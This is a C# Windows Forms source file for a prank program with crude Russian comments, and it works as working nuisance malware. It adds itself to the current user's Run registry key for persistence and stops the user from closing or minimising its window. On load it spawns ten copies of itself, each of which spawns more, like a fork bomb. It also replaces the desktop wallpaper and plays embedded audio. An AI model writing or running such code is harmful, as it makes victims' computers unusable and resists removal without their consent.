using Microsoft.Win32;
using System.Diagnostics;
using System.Media;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Windows.Forms;

namespace WinFormsApp1
{
    public partial class Form1 : Form
    {
        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);
        private const int SPI_SETDESKWALLPAPER = 20;
        private const int SPIF_UPDATEINIFILE = 0x01;
        private const int SPIF_SENDWININICHANGE = 0x02;
        public Form1()
        {
            InitializeComponent();
            this.FormBorderStyle = FormBorderStyle.FixedSingle;
            this.MaximizeBox = false;
            this.MinimizeBox = false;
            this.FormClosing += Form1_FormClosing;
            this.TopMost = true;
            SetAutoStart(true);
        }

        private void Form1_FormClosing(object? sender, FormClosingEventArgs e)
        { 
            if (e.CloseReason == CloseReason.UserClosing)
            {
                e.Cancel = true;
            }
        }
        protected override void WndProc(ref Message m)
        {
            const int WM_SYSCOMMAND = 0x0112;
            const int SC_MINIMIZE = 0xF020;

            if (m.Msg == WM_SYSCOMMAND && (m.WParam.ToInt32() & 0xFFF0) == SC_MINIMIZE)
            {
                return;
            }

            base.WndProc(ref m);
        }
        private void Form1_Load(object? sender, EventArgs e)
        {
            string exePath = Application.ExecutablePath;
            for (int i = 0; i < 10; i++) // этот скрипт порвет вам сраку (наверное)
            {
                Process.Start(exePath);
            }
            string tempPath = Path.Combine(Path.GetTempPath(), "fon.png");

            using (Stream? s = Assembly.GetExecutingAssembly().GetManifestResourceStream("fon.png"))
            using (FileStream fs = new FileStream(tempPath, FileMode.Create))
            {
                s?.CopyTo(fs);
            }

            ChangeWallpaper(tempPath);
            PlayEmbeddedMusic();
        }

        private void SetAutoStart(bool enable)
        {
            string appName = "WinFormsApp1";
            string exePath = Application.ExecutablePath;

            using (RegistryKey? key = Registry.CurrentUser.OpenSubKey(
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
            {
                if (key == null) return;

                if (enable)
                {
                    key.SetValue(appName, $"\"{exePath}\"");
                }
                else
                {
                    key.DeleteValue(appName, false);
                }
            }
        }
        private void PlayEmbeddedMusic()
        {
            try
            {
                Stream? audioStream = Assembly.GetExecutingAssembly().GetManifestResourceStream("music.wav");
                if (audioStream != null)
                {
                    SoundPlayer player = new SoundPlayer(audioStream);
                    player.Play(); // Для повтора по кругу замените на player.PlayLooping();
                }
            }
            catch (Exception ex)
            {
                MessageBox.Show("Да ска музыка не робит " + ex.Message);
            }
        }
        private void ChangeWallpaper(string imagePath)
        {
            try
            {
                SystemParametersInfo(SPI_SETDESKWALLPAPER, 0, imagePath, SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE);
            }
            catch (Exception ex)
            {
                MessageBox.Show("Ска обои не меняются " + ex.Message);
            }
        }
    }
}
